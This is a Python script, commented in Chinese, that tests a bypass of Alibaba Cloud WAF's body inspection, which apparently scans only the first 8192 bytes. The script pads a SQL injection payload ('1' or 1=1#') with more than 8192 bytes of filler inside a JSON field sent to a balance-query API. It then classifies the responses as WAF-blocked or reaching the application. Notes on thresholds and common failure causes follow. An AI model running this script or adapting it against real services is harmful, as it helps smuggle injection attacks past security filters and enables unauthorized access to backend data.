# -*- coding: utf-8 -*-
"""
阿里云 WAF 请求体内容规则「只扫前 8192 字节」—— 前缀填充绕过验证
判据：无填充 → 405 / ~2657B WAF 拦截页；载荷整体推到第 8193 字节之后 → 应用层 JSON
用法：
    python3 waf_aliyun_body_8k_prefix_bypass.py https://<HOST>/open/api/query/balance
注意：
    - 全程只读、1 req/s；requests 必须 trust_env=False（本地代理会污染结论）
    - 本脚本只做「WAF 是否被绕过」的判定，不负责证明注入成立
"""
import json, sys, time, urllib.request

UA = ("Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 "
      "(KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36")
URL = sys.argv[1] if len(sys.argv) > 1 else "https://<HOST>/open/api/query/balance"
FIELD = "userCode"          # 承载载荷的字段（按目标改）
# 无代理直连
OPENER = urllib.request.build_opener(urllib.request.ProxyHandler({}))


def post(body: bytes, ctype="application/json"):
    req = urllib.request.Request(URL, data=body, method="POST")
    req.add_header("User-Agent", UA)
    req.add_header("Content-Type", ctype)
    req.add_header("Accept", "application/json, text/plain, */*")
    try:
        with OPENER.open(req, timeout=30) as r:
            return r.status, r.read()
    except urllib.error.HTTPError as e:
        return e.code, e.read()


def payload(pad: int):
    # 载荷整体放到第 8193 字节之后：填充放在同一字段值的前缀里
    val = ("A" * pad) + "1' or 1=1#"
    body = json.dumps({
        FIELD: val,
        "sign": "x",
        "timestamp": str(int(time.time() * 1000)),   # 必须是当前 13 位毫秒
    }, ensure_ascii=False).encode()
    return body


def classify(status, data):
    """三分类：WAF 拦截 / 应用层 / 其他"""
    head = data[:400].decode("utf-8", "replace")
    if status == 405 and b"a3c0e" in data:
        return "WAF-BLOCK"
    if "text/html" in head.lower() or "<!doctype html" in head.lower():
        return "WAF/HTML-OTHER"
    return "APP-LAYER"


# ① 基线 → ② 8192 偏移 → ③ 阈值二分（只在必要时扩大）
plan = [0, 8192, 8000, 4096, 8191, 8193]
for pad in plan:
    body = payload(pad)
    st, data = post(body)
    print(json.dumps({
        "pad": pad,
        "req_bytes": len(body),
        "status": st,
        "len": len(data),
        "class": classify(st, data),
        "body": data[:160].decode("utf-8", "replace"),
    }, ensure_ascii=False))
    time.sleep(1)

# 判定规则：
#   pad=0        → WAF-BLOCK（405 / 2657B / data-spm=a3c0e）
#   pad=8192     → APP-LAYER（如 500 / 61B {"code":500,...}）→ 绕过成立
#   pad=8000/8191→ 仍 WAF-BLOCK → 阈值确为 8192 字节
#
# 常见失败原因：
#   1. 填充放在载荷之后（同一字段值里 A 必须在前）
#   2. 用了 query 串填充（本类规则只作用于 body）
#   3. 走了系统代理，拿到的是代理/挑战页
#   4. 目标对整包体积上限 < 8KB+（403/413 交替），换更短的载荷
#   5. 结尾 timestamp 过期，业务层回「请求失效」，误判成 WAF 放行以外的结果